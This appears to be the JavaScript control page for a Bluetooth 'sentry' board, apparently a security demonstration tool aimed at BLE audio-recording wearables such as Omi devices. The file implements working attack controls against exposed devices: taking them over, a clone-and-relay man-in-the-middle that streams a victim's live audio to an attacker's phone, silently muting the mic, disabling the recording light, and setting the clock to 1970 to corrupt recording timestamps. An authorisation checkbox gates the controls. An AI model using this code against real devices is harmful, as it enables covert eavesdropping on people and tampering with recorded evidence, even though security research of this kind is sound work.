// bugged out — sentry board control. Talks to a bugged-out-sentry board over Web
// Bluetooth: live detections, warmer/colder RSSI, and buzz / take over / MITM /
// release. A module, so its names never collide with the direct reader in app.js.
// All of its DOM ids are prefixed "sy-".
const SVC = "b0dd1e55-0001-4b7a-9c3e-0f1a2b3c4d5e";
const DET = "b0dd1e55-0002-4b7a-9c3e-0f1a2b3c4d5e";
const CMD = "b0dd1e55-0003-4b7a-9c3e-0f1a2b3c4d5e";
const STA = "b0dd1e55-0004-4b7a-9c3e-0f1a2b3c4d5e";
const INFO = "b0dd1e55-0005-4b7a-9c3e-0f1a2b3c4d5e";   // read-back of the held device's settings
// Firmware log: a SEPARATE GATT service that streams the board's own log (replays ~4KB
// of history on subscribe, then live). A fallback view if the on-board screen is dead.
const LOG_SVC  = "b0dd1e55-0010-4b7a-9c3e-0f1a2b3c4d5e";
const LOG_CHAR = "b0dd1e55-0011-4b7a-9c3e-0f1a2b3c4d5e";
const LOG_CTRL = "b0dd1e55-0012-4b7a-9c3e-0f1a2b3c4d5e";   // write 'A' all stored / 'B' this boot / 'L' live
let logCtrlChar = null;
// The sentry control interface is PIN-protected: subscribing/commanding needs an
// authenticated (paired) link. The OS shows its own passkey prompt; we never display
// or log the passkey itself (this page is public). This spots that class of failure.
function isAuthErr(e){
  const s = (e && (e.name + " " + e.message) || "").toLowerCase();
  return s.includes("security") || s.includes("authenticat") || s.includes("not allowed") ||
         s.includes("notallowed") || s.includes("network") || s.includes("encrypt") || s.includes("paired");
}

const $ = (id) => document.getElementById(id);
const devs = new Map();           // addr -> record
const cards = new Map();          // addr -> { el, refs, stateKey } so we update in place, never rebuild mid-click
let server = null, cmdChar = null;
let targetMac = null;             // MAC of the device the board currently holds, or null
let targetMode = "scan";          // scan | held | mitm | buzz (from the status channel)
let buzzLatched = false;          // continuous-buzz latch on the held device (authoritative from status)
let micMuted = false, ledOff = false;   // optimistic held-device toggle state (reset on release)
let mitmVictim = false;           // a victim app is connected to the clone (MITM success)
let mitmFwd = 0;                  // audio frames relayed through the clone to the victim
let pendingAddr = null, pendingKind = "", pendTimer = 0;   // take over / MITM in flight, before the board confirms
let heldInfo = null;              // {gain,dim,mute,m15,charging,batt,codec,name}: what the held device actually exposes
let savedGain = 6;               // remember gain before a hardware mute (gain=0) so unmute restores it
let optGain = null;              // optimistic mic-gain while a change is in flight, so rapid -/+ taps step from the pending value, not a stale read-back
let buzzPending = false;          // a buzz toggle is in flight; ignore further taps until it settles
let renameDraft = null;           // preserve a half-typed new name across re-renders (reset on target change)
let armed = false;                // attack controls are locked until the operator ticks the authorisation box
const STALE_MS = 90000;           // drop a device from the live list if unheard this long. Generous so a
                                  // bonded recorder that advertises only every 30-60s (e.g. Plaud) stays on
                                  // the list between adverts instead of flickering out. The board also replays
                                  // its whole detection table on subscribe, so everything shows on connect.

// Bare MAC from an address string (drops the " (random)"/" (public)" suffix), upper-cased.
function macOf(s){ const m = (s||"").match(/([0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5})/); return m ? m[1].toUpperCase() : null; }
// Robust identity key: the MAC if present, else the whole string upper-cased, so the
// held device still matches even if the board ever reports a non-colon target form.
function addrKey(s){ return macOf(s) || (s||"").toUpperCase().trim(); }
// Display name of the device the board currently holds.
function heldName(){ if(!targetMac) return ""; for(const d of devs.values()) if(addrKey(d.addr)===targetMac) return d.dev; return targetMac; }
// Brief green flash on a button so a click that only shows in the log also reads on-card.
function flash(b){ if(!b) return; b.classList.add("flash"); setTimeout(()=>b.classList.remove("flash"), 450); }

function log(m){ const c=$("sy-console"); if(!c) return; c.textContent += m+"\n"; c.scrollTop=c.scrollHeight; }

// Firmware log stream (device console over BLE). Chunks can split mid-line, so buffer
// until a newline; strip CRLF; cap the pane so it can't grow without bound.
let fwLogBuf = "";       // partial chunk awaiting a newline
let fwLogFull = "";      // the COMPLETE received log, for Download ('All stored' can be MBs)
function onFwLog(ev){ ingestFwLog(new TextDecoder().decode(ev.target.value)); }
function ingestFwLog(text){
  fwLogFull += text;
  if (fwLogFull.length > 12*1024*1024) fwLogFull = fwLogFull.slice(-10*1024*1024);   // safety cap ~12MB
  const pane = $("sy-fwlog"); if(!pane) return;
  fwLogBuf += text;
  let nl, added = "";
  while ((nl = fwLogBuf.indexOf("\n")) >= 0){
    added += fwLogBuf.slice(0, nl).replace(/\r$/, "") + "\n";
    fwLogBuf = fwLogBuf.slice(nl + 1);
  }
  if (!added) return;
  pane.textContent += added;
  // Trim the visible pane to the last 600 lines only when it grows large, not on every
  // chunk, so a multi-MB 'All stored' replay doesn't turn into O(n^2) DOM churn.
  if (pane.textContent.length > 100000){
    const lines = pane.textContent.split("\n");
    if (lines.length > 600) pane.textContent = lines.slice(-600).join("\n");
  }
  pane.scrollTop = pane.scrollHeight;
}
// Save the complete received firmware log as a .txt (the pane only shows the tail).
function downloadFwLog(){
  const text = fwLogFull || ($("sy-fwlog") ? $("sy-fwlog").textContent : "");
  if (!text){ log("no firmware log captured yet"); return; }
  const blob = new Blob([text], { type: "text/plain" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "sentry-firmware-log-" + new Date().toISOString().replace(/[:.]/g, "-") + ".txt";
  document.body.appendChild(a); a.click(); a.remove();
  setTimeout(()=>URL.revokeObjectURL(url), 2000);
  log("firmware log downloaded (" + text.length + " bytes)");
}
// Firmware-log replay control (char 0012): 'A' all stored (can be large), 'B' this boot, 'L' live.
function setLogButtons(on){ ["sy-logAll","sy-logBoot","sy-logLive","sy-btnDeleteLog"].forEach(id=>{ const b=$(id); if(b) b.disabled=!on; }); }
function writeLogCtrl(ch, label){
  if(!logCtrlChar){ log("firmware-log control unavailable"); return; }
  logCtrlChar.writeValue(new TextEncoder().encode(ch))
    .then(()=>log("firmware log: "+label))
    .catch(e=>{ if(isAuthErr(e)) log("firmware-log control needs pairing: enter the sentry passkey when prompted"); else log("log ctrl error: "+e); });
}

// RSSI (dBm) -> warmer/colder. -35 hot, -95 cold.
function warmth(rssi){
  const t = Math.max(0, Math.min(1, (rssi + 95) / 60));  // 0 cold .. 1 hot
  const hue = 220 - 220 * t;        // 220 blue -> 0 red
  const label = t > 0.8 ? "RIGHT HERE" : t > 0.6 ? "very warm" : t > 0.4 ? "warm" : t > 0.2 ? "cool" : "cold";
  return { pct: Math.round(t*100), color: `hsl(${hue},80%,50%)`, label };
}
function esc(s){ return (s||"").replace(/[&<>"]/g, c=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;"}[c])); }
// epoch seconds (0 = board clock not set yet) -> local time string.
function tstr(epoch){ return epoch ? new Date(epoch*1000).toLocaleTimeString() : "—"; }

// The board has no RTC, only uptime, so its detection log is timestamp-less until
// we tell it the time. Set the board clock to this browser's UTC clock on connect
// (cmd 0x06 + u32 LE epoch); from then on every detection carries a real wall time,
// which is what makes the log useful for correlating when a device was encountered.
function setBoardClock(){
  if(!cmdChar) return Promise.resolve();
  const e = Math.floor(Date.now()/1000);
  const cmd = new Uint8Array([0x06, e & 0xff, (e>>8) & 0xff, (e>>16) & 0xff, (e>>24) & 0xff]);
  return cmdChar.writeValue(cmd)
    .then(()=>log("board clock set to "+new Date(e*1000).toLocaleString()))
    .catch(err=>log("clock set failed: "+err));
}

// Build a card skeleton once; render() then updates its parts in place so that a
// detection arriving mid-click never destroys the button under the cursor.
function createCard(){
  const el = document.createElement("div"); el.className = "dev";
  el.innerHTML = `
    <div class="dev-top">
      <span class="dev-name"></span>
      <span class="pill bad badge" style="background:#b00020;color:#fff;display:none"></span>
      <span class="pill scope"></span>
      <span class="dev-addr"></span>
    </div>
    <div class="meter-wrap"><i></i></div>
    <div class="dev-foot"><span><span class="warmcold warm"></span> · <span class="rssi-num rssi"></span> · <span class="seen"></span></span></div>
    <div class="dev-caps caps" style="margin-top:6px;font-size:12px;opacity:.85;line-height:1.5"></div>
    <div class="dev-info info" style="display:none;margin-top:8px;font-size:13px;background:#0000000a;border-radius:8px;padding:8px 10px"></div>
    <div class="mitm-status mitm" style="display:none;margin-top:8px;font-size:13px;font-weight:600"></div>
    <div class="dev-actions actions" style="margin-top:10px;display:flex;flex-wrap:wrap;align-items:center;gap:6px"></div>`;
  const q = s => el.querySelector(s);
  return { el, stateKey:"", refs:{
    name:q(".dev-name"), badge:q(".badge"), scope:q(".scope"), addr:q(".dev-addr"),
    meter:q(".meter-wrap > i"), warm:q(".warm"), rssi:q(".rssi"), seen:q(".seen"),
    caps:q(".caps"), info:q(".info"), mitm:q(".mitm"), actions:q(".actions") } };
}

// A string that changes only when the device's CONTROL state changes, so we know
// when (and only when) to rebuild its buttons.
function stateKey(d, s){
  if (s.isPending) return "pending:" + s.pendKind;
  if (s.otherBusy) return "other:" + (heldName() || "busy");
  if (s.isTarget)  return s.isMitm ? "mitm" : (isOmiFamily(d.dev)
      ? ("held-omi:"+(buzzLatched?"b":"")+(heldInfo ? ("i"+heldInfo.m15+":"+heldInfo.mute+":"+heldInfo.dim+":"+heldInfo.gain) : "noinfo"))
      : "held-generic");
  if (s.inScope)   return "idle:" + (armed ? "armed" : "locked");
  return "static";
}

function buildActions(c, d, s){
  const a = c.refs.actions; a.innerHTML = ""; a.className = "dev-actions actions";   // reset grid class between states
  const note = t => { const sp=document.createElement("span"); sp.textContent=t; sp.style.cssText="font-size:13px;opacity:.75"; a.appendChild(sp); };
  const mkBtn = (cls, text, onclick) => { const b=document.createElement("button"); b.className=cls; b.textContent=text; b.onclick=onclick; a.appendChild(b); return b; };
  const act = (cls, text, fn) => mkBtn(cls, text, (ev) => { fn(); flash(ev.currentTarget); });   // fires + flashes for feedback
  const epochLE = (e=Math.floor(Date.now()/1000)) => [e&0xff,(e>>8)&0xff,(e>>16)&0xff,(e>>24)&0xff];
  if (s.isPending) { note((s.pendKind === "mitm" ? "Starting MITM on " : "Taking over ") + d.dev + "…"); return; }
  if (s.otherBusy) { note("unavailable, the board is holding " + (heldName() || "another device")); return; }
  if (s.isTarget) {
    if (s.isMitm) { mkBtn("btn danger", "Stop MITM", () => release()); return; }  // relay status shows in the mitm line
    // Control actions act over the live held link and keep it held. They are driven
    // by heldInfo (read back from THIS device), so we only offer what it exposes.
    if (isOmiFamily(d.dev)) {
      a.classList.add("held-grid");   // fixed grid: buttons never shift when a label changes width
      const I = heldInfo, reread = () => setTimeout(readSettings, 600);
      mkBtn("btn" + (buzzLatched ? " primary" : ""), buzzLatched ? "Stop buzzing" : "Buzz it", () => toggleBuzz(d.addr));
      if (!I) { note("reading its settings…"); mkBtn("btn danger sy-release", "Release", () => release()); return; }
      // Mute: via 0x15 on current firmware, else hardware mute by setting mic gain to 0.
      const canMute = I.m15 || I.gain >= 0;
      if (canMute) {
        const muted = I.m15 ? I.mute === 1 : I.gain === 0;
        act("btn" + (muted ? " primary" : ""), muted ? "Mic: muted (unmute)" : "Mute its mic", () => {
          if (I.m15) sendCtrl(d.addr, 0x15, [muted?0x00:0x01], muted?"Unmute mic":"Mute mic");
          else { if (!muted && I.gain > 0) savedGain = I.gain;
                 sendCtrl(d.addr, 0x12, [muted?(savedGain||6):0x00], muted?("Unmute (mic gain "+(savedGain||6)+")"):"Mute (mic gain 0)"); }
          reread();
        });
      } else note("mute: not on this firmware");
      if (I.dim >= 0) {
        const off = I.dim === 0;
        act("btn" + (off ? " primary" : ""), off ? "Light: off (turn on)" : "Turn its light off",
          () => { sendCtrl(d.addr, 0x11, [off?0x64:0x00], off?"Turn recording light on":"Turn recording light off"); reread(); });
      }
      if (I.gain >= 0) {
        const base = () => (optGain != null ? optGain : (I.gain || 0));
        act("btn", "Gain -", () => { const g=Math.max(0,base()-1); optGain=g; sendCtrl(d.addr,0x12,[g],"Set mic gain "+g); reread(); });
        act("btn", "Gain +", () => { const g=Math.min(8,base()+1); optGain=g; sendCtrl(d.addr,0x12,[g],"Set mic gain "+g); reread(); });
      }
      act("btn", "Clock: set to now", () => sendCtrl(d.addr, 0x31, epochLE(), "Set clock to now"));
      act("btn", "Clock: wreck it (1970)", () => sendCtrl(d.addr, 0x31, epochLE(0), "Tamper clock to 1970, bogus recording timestamps"));
      if (I.m15) {   // devName (rename) only exists alongside 0x15; on older firmware 0x14 is mute, so never write it
        const grp = document.createElement("div"); grp.className = "sy-rename";
        const inp = document.createElement("input"); inp.className="txt"; inp.placeholder="new name";
        inp.value = (renameDraft != null ? renameDraft : (I.name || ""));
        inp.oninput = () => { renameDraft = inp.value; };   // survive the rebuild an INFO update triggers
        grp.appendChild(inp);
        const rb = document.createElement("button"); rb.className="btn"; rb.textContent="Rename";
        rb.onclick = (ev) => { const nm=(inp.value||"").slice(0,24); if(!nm) return; sendCtrl(d.addr,0x14,[...new TextEncoder().encode(nm)],"Rename to '"+nm+"'"); renameDraft=null; reread(); flash(ev.currentTarget); };
        grp.appendChild(rb); a.appendChild(grp);
      } else note("rename: not on this firmware");
      act("btn", "Re-read levels", () => readSettings());
    } else { note("held off-air. Control writes need this model's characteristics mapped."); }
    mkBtn("btn danger sy-release", "Release", () => release());
    return;
  }
  if (s.inScope) {
    const t = mkBtn("btn danger sy-attack", "Take over", () => startTarget(d.addr, 0x03, "Take over (hold off-air)"));
    const m = mkBtn("btn danger sy-attack", "Clone & eavesdrop (MITM)", () => startTarget(d.addr, 0x05, "Clone and relay to a victim app (MITM)"));
    if (!armed) { t.disabled = m.disabled = true; t.title = m.title = "Tick the authorisation box to arm the attack controls"; }
  }
}

function render(){
  // The held device floats to the top (the one live card); the rest sort by signal.
  // STABLE order: iterate devices in first-seen order (devs Map preserves it) and
  // never re-sort by RSSI, so cards do not shuffle under the cursor. Only new cards
  // are appended; the held card floats to the top once when it becomes held.
  const now = Date.now();
  // While a target is held/pending the board is off-air scanning, so nothing refreshes
  // the other devices: keep them (dimmed) rather than pruning them away and popping them
  // back on release. Prune only while genuinely scanning.
  const canPrune = !targetMac && !pendingAddr;
  if (canPrune) for(const [addr, d] of devs) { if (now - (d.lastSeen || 0) > STALE_MS) devs.delete(addr); }
  const all = [...devs.values()];
  $("sy-count").textContent = all.length;
  $("sy-nearest").textContent = all.length ? Math.max(...all.map(d => d.rssi)) : "—";
  $("sy-empty").style.display = all.length ? "none" : "";
  const el = $("sy-devs");
  const busy = !!targetMac || !!pendingAddr;
  const pendKey = pendingAddr ? addrKey(pendingAddr) : null;
  const seen = new Set();
  for(const d of all){
    seen.add(d.addr);
    const k = addrKey(d.addr);
    const w = warmth(d.rssi);
    const inScope = !!(d.scope && d.scope.startsWith("in-scope"));
    const caps = capsFor(d.dev, d.scope);
    const isTarget = !!(targetMac && k === targetMac);
    const isPending = !!(pendKey && k === pendKey && !isTarget);
    const otherBusy = busy && !isTarget && !isPending;
    const isMitm = isTarget && targetMode === "mitm";
    const s = { isTarget, isPending, otherBusy, isMitm, inScope, pendKind: pendingKind };
    let c = cards.get(d.addr);
    const isNew = !c;
    if (isNew) { c = createCard(); cards.set(d.addr, c); }
    c.el.className = "dev" + (isTarget ? " held" : "") + (otherBusy ? " unavailable" : "");
    const r = c.refs;
    r.name.textContent = d.dev;
    r.badge.textContent = isTarget ? (isMitm ? (mitmVictim ? (mitmFwd > 0 ? "MITM: RELAYING" : "MITM: VICTIM CONNECTED") : "MITM: ARMED") : "YOU HAVE CONTROL") : "";
    r.badge.style.display = isTarget ? "" : "none";
    // plain-language scope for the audience (raw string stays in the log)
    const scopeLabel = inScope ? "EXPOSED (open)" : d.scope && d.scope.includes("bonded") ? "PROTECTED (encrypted)" : d.scope && d.scope.includes("not on BLE") ? "not a BLE audio link" : "scope unknown";
    r.scope.textContent = scopeLabel; r.scope.className = "pill scope " + (inScope ? "bad" : "unk");
    r.addr.textContent = d.addr + (d.name ? (" · '" + d.name + "'") : "");
    r.meter.style.width = w.pct + "%"; r.meter.style.background = w.color;
    r.warm.textContent = w.label; r.warm.style.color = w.color;
    r.rssi.textContent = d.rssi + " dBm";
    r.seen.textContent = "seen " + d.n + "×" + (d.first ? (" · first " + tstr(d.first) + ", last " + tstr(d.last)) : "");
    const fw = caps.firmware ? ('<br><span style="color:' + (caps.fwOpen ? "#b00020" : "#0a7d2c") + '"><strong>Firmware: ' + (caps.fwOpen ? "OPEN" : "LOCKED") + '</strong></span> ' + esc(caps.firmware)) : "";
    r.caps.innerHTML = "<strong>What this exposes:</strong> " + esc(caps.summary) + fw;
    if (isMitm) {
      r.mitm.style.display = "";
      if (!mitmVictim) { r.mitm.textContent = "cloned and on air; waiting for a victim app to connect to the clone…"; r.mitm.style.color = "#b00020"; }
      else if (mitmFwd > 0) { r.mitm.textContent = "✓ LIVE AUDIO now streaming to the attacker's phone (" + mitmFwd + " frames)"; r.mitm.style.color = "#0a7d2c"; }
      else { r.mitm.textContent = "victim app connected to the clone; waiting for the first audio frame…"; r.mitm.style.color = "#b36b00"; }
    } else { r.mitm.style.display = "none"; }
    // Live levels read back from the held device (what it actually exposes).
    if (isTarget && !isMitm && heldInfo) {
      const I = heldInfo, muted = I.m15 ? I.mute === 1 : (I.gain === 0);
      const bits = [];
      if (I.batt >= 0) bits.push("battery " + I.batt + "%");
      if (I.codec >= 0) bits.push("codec " + (I.codec === 21 || I.codec === 20 ? "Opus" : I.codec === 1 ? "PCM" : I.codec));
      if (I.gain >= 0) bits.push("mic gain " + I.gain + "/8");
      if (I.dim >= 0) bits.push("LED " + I.dim + "%");
      bits.push("mic " + (muted ? "MUTED" : "live"));
      if (I.charging >= 0) bits.push(I.charging ? "charging" : "on battery");
      if (I.m15 && I.name) bits.push("name '" + I.name + "'");
      r.info.style.display = "";
      r.info.innerHTML = "<strong>Live levels:</strong> " + esc(bits.join(" · "));
    } else { r.info.style.display = "none"; }
    const sk = stateKey(d, s);
    if (c.stateKey !== sk) { buildActions(c, d, s); c.stateKey = sk; }   // rebuild buttons only on state change
    if (isNew) el.appendChild(c.el);   // append new cards only; existing cards never move (clicks stay put)
  }
  // Keep DOM order = held card first, then first-seen order; move only cards that are out of place.
  const want = all.slice().sort((a,b)=>{ const ah=targetMac&&addrKey(a.addr)===targetMac?0:1, bh=targetMac&&addrKey(b.addr)===targetMac?0:1; return ah-bh; });
  want.forEach((d,i)=>{ const c=cards.get(d.addr); if (c && el.children[i] !== c.el) el.insertBefore(c.el, el.children[i] || null); });
  for(const [addr, c] of cards) { if (!seen.has(addr)) { c.el.remove(); cards.delete(addr); } }
}

function onDetection(ev){
  let r; try { r = JSON.parse(new TextDecoder().decode(ev.target.value)); } catch(e){ return; }
  ingestDetection(r);
}
function ingestDetection(r){
  const rec = devs.get(r.addr) || {};
  Object.assign(rec, { dev:r.dev, addr:r.addr, name:r.name, rssi:r.rssi, scope:r.scope, n:r.n, first:r.first, last:r.last, lastSeen: Date.now() });
  devs.set(r.addr, rec);
  if (r.new) log(`${tstr(r.first)}  DETECTED ${r.dev}  ${r.addr}  ${r.rssi} dBm  (${r.scope})`);
  render();
}

// Omi-family devices share one firmware, so we know their full control surface.
function isOmiFamily(devLabel){ return /\bomi\b|friend \(basedhardware|openglass/i.test(devLabel||""); }

// What is achievable on a device, for the per-device readout. Mirrors the feature
// matrix (takeover-poc/FEATURE-MATRIX.md): generic abuse follows from scope, the
// bespoke control surface from what we have mapped. firmware = the OTA/DFU verdict.
function capsFor(dev, scope){
  const s = scope || "";
  if (s.startsWith("in-scope")) {
    if (isOmiFamily(dev)) return {
      summary: "fully exposed: listen live, silence it, blind its recording light, rewrite its clock, read its stored audio, or clone it.",
      firmware: "signed images (no unsigned push)", fwOpen: false };
    return {
      summary: "fully exposed: listen to its live audio and clone it to a victim app. Model-specific control writes need its own characteristics mapped.",
      firmware: "unauthenticated SMP on some open devices (e.g. Fieldy); see the feature matrix", fwOpen: true };
  }
  if (s.includes("bonded")) return { summary: "bonded / encrypted link: detectable, but cannot be intercepted or driven.", firmware: null };
  if (s.includes("not on BLE")) return { summary: "audio does not cross a phone-facing BLE link: detectable only.", firmware: null };
  return { summary: "scope unknown: detectable; needs a scan to confirm what is reachable.", firmware: null };
}

function parseAddr(addrStr){
  const m = (addrStr||"").match(/([0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5})/);
  if(!m) return null;
  return { le: m[1].split(":").map(h=>parseInt(h,16)).reverse(),  // display is MSB-first; a.val is LE
           type: /public/i.test(addrStr) ? 0 : 1 };               // wearables use random addrs
}

// op: 0x03 takeover(hold), 0x05 MITM. Cmd = [op, addr_type, 6 bytes LE].
function sendTarget(addrStr, op){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  const a = parseAddr(addrStr);
  if(!a){ log("cannot parse address"); return; }
  const cmd = new Uint8Array([op, a.type, ...a.le]);
  cmdChar.writeValue(cmd).catch(e=>{ log("cmd error: "+e); pendingAddr=null; render(); });
}
// Take over / MITM with a pending state: confirm, show "taking over…", disable other
// cards, and clear when the board confirms via status (or a timeout).
function startTarget(addrStr, op, label){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  if(!armed){ log("locked: tick the authorisation box to arm the attack controls"); const el=$("sy-arm"); if(el){ el.focus(); const w=el.closest(".arm"); if(w){ w.classList.add("flash"); setTimeout(()=>w.classList.remove("flash"),600); } } return; }
  if(targetMac || pendingAddr){ log("board is busy with another device; release it first"); return; }
  pendingAddr = addrStr; pendingKind = (op === 0x05) ? "mitm" : "take";
  log(label+" requested on "+addrStr);
  render();
  sendTarget(addrStr, op);
  clearTimeout(pendTimer);
  pendTimer = setTimeout(()=>{ if(pendingAddr===addrStr){ pendingAddr=null; render(); log("no response from the board, try again (is the device free of its phone?)"); } }, 6000);
}

// Control-write abuse: write one characteristic over the held link (Omi family).
// Cmd = [0x07, addr_type, 6 bytes LE, sel, ...value]. The log says "sent to board":
// it confirms the command reached the sentry, not that the target honoured it.
function sendCtrl(addrStr, sel, value, label){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  const a = parseAddr(addrStr);
  if(!a){ log("cannot parse address"); return; }
  const cmd = new Uint8Array([0x07, a.type, ...a.le, sel, ...value]);
  cmdChar.writeValue(cmd).then(()=>log(label+": sent to board")).catch(e=>log("cmd error: "+e));
}
// Latching buzz: [0x01, type, 6 addr, mode] where mode 1=latch on, 2=latch off.
// The board pulses the held device until off / release / disconnect. buzzLatched is
// optimistic here but reconciled authoritatively from the status channel (r.buzz).
function toggleBuzz(addrStr){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  if(buzzPending){ return; }   // a toggle is already in flight; a double-tap must not send two "on"s
  const a = parseAddr(addrStr); if(!a){ log("cannot parse address"); return; }
  const want = !buzzLatched;
  buzzPending = true;
  const cmd = new Uint8Array([0x01, a.type, ...a.le, want ? 1 : 2]);
  cmdChar.writeValue(cmd)
    .then(()=>{ buzzLatched = want; log(want?"buzz latched on: sent to board":"buzz off: sent to board"); buzzPending = false; render(); })
    .catch(e=>{ log("cmd error: "+e); buzzPending = false; render(); });
}
// Ask the board to read the held device's settings and report them over INFO.
function readSettings(){ if(cmdChar) cmdChar.writeValue(new Uint8Array([0x08])).catch(e=>log("cmd error: "+e)); }
function onInfo(ev){
  let r; try { r = JSON.parse(new TextDecoder().decode(ev.target.value)); } catch(e){ return; }
  ingestInfo(r);
}
function ingestInfo(r){
  if (!targetMac) return;   // levels only make sense for a held target; drop a late reply after release
  heldInfo = r;
  optGain = null;           // real gain has arrived; stop stepping from the optimistic value
  if (r.gain > 0) savedGain = r.gain;
  log("levels: gain="+r.gain+" LED="+r.dim+" mute="+(r.m15?r.mute:(r.gain===0?1:0))+" batt="+r.batt+"% codec="+r.codec+(r.m15&&r.name?(" name='"+r.name+"'"):""));
  render();
}
function release(){
  if(!cmdChar){ log("not connected"); return; }
  buzzLatched = false; micMuted = false; ledOff = false; heldInfo = null; pendingAddr = null; clearTimeout(pendTimer);
  optGain = null; buzzPending = false; savedGain = 6; renameDraft = null;   // per-device state: do not carry gain/latch/name to the next target
  cmdChar.writeValue(new Uint8Array([0x04])).then(()=>log("release: sent to board")).catch(e=>log("cmd error: "+e));
  render();   // optimistic: drop the control panel immediately, status confirms
}
function onStatus(ev){
  let r; try { r = JSON.parse(new TextDecoder().decode(ev.target.value)); } catch(e){ return; }
  ingestStatus(r);
}
function ingestStatus(r){
  const held = r.mode && r.mode !== "scan";
  const was = targetMac;
  const wasVictim = mitmVictim;
  const wasFwd = mitmFwd;
  targetMode = r.mode || "scan";
  targetMac = held ? addrKey(r.target) : null;
  pendingAddr = null; clearTimeout(pendTimer);          // the board has settled; clear any pending op
  buzzLatched = !!r.buzz;                                // authoritative latch state from the board
  buzzPending = false;                                  // board has spoken; any optimistic buzz toggle is resolved
  mitmVictim = held && r.mode === "mitm" ? !!r.victim : false;
  if (r.fwd !== undefined) mitmFwd = r.fwd;              // only overwrite when present (no flicker to 0)
  if (targetMac !== was) { optGain = null; savedGain = 6; heldInfo = null; renameDraft = null; }   // new target: do not carry the last one's levels
  if (held && targetMac && ![...devs.values()].some(d => addrKey(d.addr) === targetMac)) {
    // Reconnected or reloaded while the board still holds a target: it is off-air so no
    // detection will arrive for it. Synthesize a card so the operator gets a held panel
    // with Release, instead of a contradictory "holding …" header over "No detections".
    devs.set(r.target, { dev:"held device", addr:r.target, name:"", rssi:-60,
                         scope:"in-scope (held)", n:0, first:r.clock||0, last:r.clock||0, lastSeen:Date.now() });
  }
  if (!held) { buzzLatched = false; mitmVictim = false; mitmFwd = 0; micMuted = false; ledOff = false; heldInfo = null;
    if (was) for (const d of devs.values()) d.lastSeen = Date.now(); }   // release: grace period so cards don't prune-pop before the next scan
  if (mitmVictim && !wasVictim) log("MITM: a victim app connected to the clone (waiting for audio)");
  if (mitmVictim && mitmFwd > 0 && wasFwd === 0) log("✓ MITM success: live audio is now relaying to the victim app");
  render();   // status drives the card states (held card + dimmed others)
  const nm = heldName();
  $("sy-mode").textContent = held ? ((r.mode === "mitm" ? "MITM on " : "holding ") + (nm || r.target)) : "scanning";
  $("sy-mode").className = held ? "pill bad" : "pill good";
  if (!held && was) log("target released. If it reconnected to its own phone, we lost it");
  const clk = r.clock ? (", board clock "+tstr(r.clock)) : ", board clock unset";
  log("status: "+r.mode+(held?(" "+(nm||r.target)):"")+clk);
  if (held && targetMac !== was) {   // just became held: bring the live card into view and read its levels
    const h = document.querySelector("#sy-devs .dev.held");
    if (h && h.scrollIntoView) h.scrollIntoView({ behavior:"smooth", block:"center" });
    if (r.mode !== "mitm") setTimeout(readSettings, 1400);   // after the link settles
  }
}

async function connect(){
  try{
    log("requesting sentry board ...");
    const dev = await navigator.bluetooth.requestDevice({ filters:[{ services:[SVC] }], optionalServices:[SVC, LOG_SVC] });
    dev.addEventListener("gattserverdisconnected", onDisc);
    server = await dev.gatt.connect();
    const svc = await server.getPrimaryService(SVC);
    const det = await svc.getCharacteristic(DET);
    cmdChar = await svc.getCharacteristic(CMD);
    // The control interface is PIN-protected, so subscribing to detections is the first
    // authenticated step: it triggers the OS pairing/passkey prompt. Pair once here and
    // every other channel + command is then on the authenticated link.
    log("pairing with the sentry: enter the sentry passkey if your OS/browser asks");
    await det.startNotifications();
    det.addEventListener("characteristicvaluechanged", onDetection);
    try {
      const sta = await svc.getCharacteristic(STA);
      await sta.startNotifications();
      sta.addEventListener("characteristicvaluechanged", onStatus);
    } catch(e){ log("status channel unavailable: "+e); }
    try {
      const inf = await svc.getCharacteristic(INFO);
      await inf.startNotifications();
      inf.addEventListener("characteristicvaluechanged", onInfo);
    } catch(e){ log("info channel unavailable (update the board firmware): "+e); }
    try {
      const lsvc = await server.getPrimaryService(LOG_SVC);
      const lc = await lsvc.getCharacteristic(LOG_CHAR);
      await lc.startNotifications();
      lc.addEventListener("characteristicvaluechanged", onFwLog);
      try { logCtrlChar = await lsvc.getCharacteristic(LOG_CTRL); } catch(e){ logCtrlChar = null; }
      setLogButtons(!!logCtrlChar);
      log("firmware log attached (device console over BLE)");
    } catch(e){ setLogButtons(false); log("firmware-log channel unavailable (older board firmware): "+e); }
    $("sy-connState").textContent = "connected"; $("sy-connState").className = "pill good";
    $("sy-btnConnect").disabled = true; $("sy-btnDisconnect").disabled = false;
    log("connected to "+(dev.name||"sentry")+"; listening for detections");
    // Setting the clock makes the board emit a status notification, which lands as our
    // initial state snapshot: if it is already holding/MITMing a target, the UI shows it
    // rather than falsely claiming "scanning".
    await setBoardClock();
  }catch(e){
    if (isAuthErr(e)) log("pairing needed: this board is PIN-protected. Enter the sentry passkey when your OS prompts, then press Connect again.");
    else log("connect error: "+e);
    try { if (server && server.connected) server.disconnect(); } catch(_){}
  }
}
function onDisc(){
  const wasHolding = !!targetMac || !!pendingAddr;   // dropped mid-hold OR mid-takeover: the board may STILL be holding the target
  $("sy-connState").textContent="not connected"; $("sy-connState").className="pill bad";
  $("sy-btnConnect").disabled=false; $("sy-btnDisconnect").disabled=true; cmdChar=null;
  targetMac=null; targetMode="scan"; buzzLatched=false; buzzPending=false; micMuted=false; ledOff=false; optGain=null; savedGain=6; renameDraft=null;
  pendingAddr=null; clearTimeout(pendTimer); mitmVictim=false; mitmFwd=0; heldInfo=null;
  fwLogBuf=""; fwLogFull="";   // reset the firmware-log capture so a reconnect's replay starts clean (no dupes)
  logCtrlChar=null; setLogButtons(false);
  devs.clear();   // the list is live-from-board; drop it so no stale cards linger across a reconnect
  if (wasHolding) {
    $("sy-mode").textContent="board state unknown"; $("sy-mode").className="pill bad";
    log("sentry disconnected WHILE HOLDING A TARGET. The board may still be holding/buzzing it: reconnect and Release, or power-cycle the board.");
  } else {
    $("sy-mode").textContent="scanning"; $("sy-mode").className="pill good";
    log("sentry disconnected");
  }
  render();
}

// ---- Rehearsal / offline demo mode (?demo=1) ------------------------------
// A self-contained fake board so the whole operator flow can be rehearsed with
// no hardware, and as a fallback if BLE will not connect in a hostile RF room
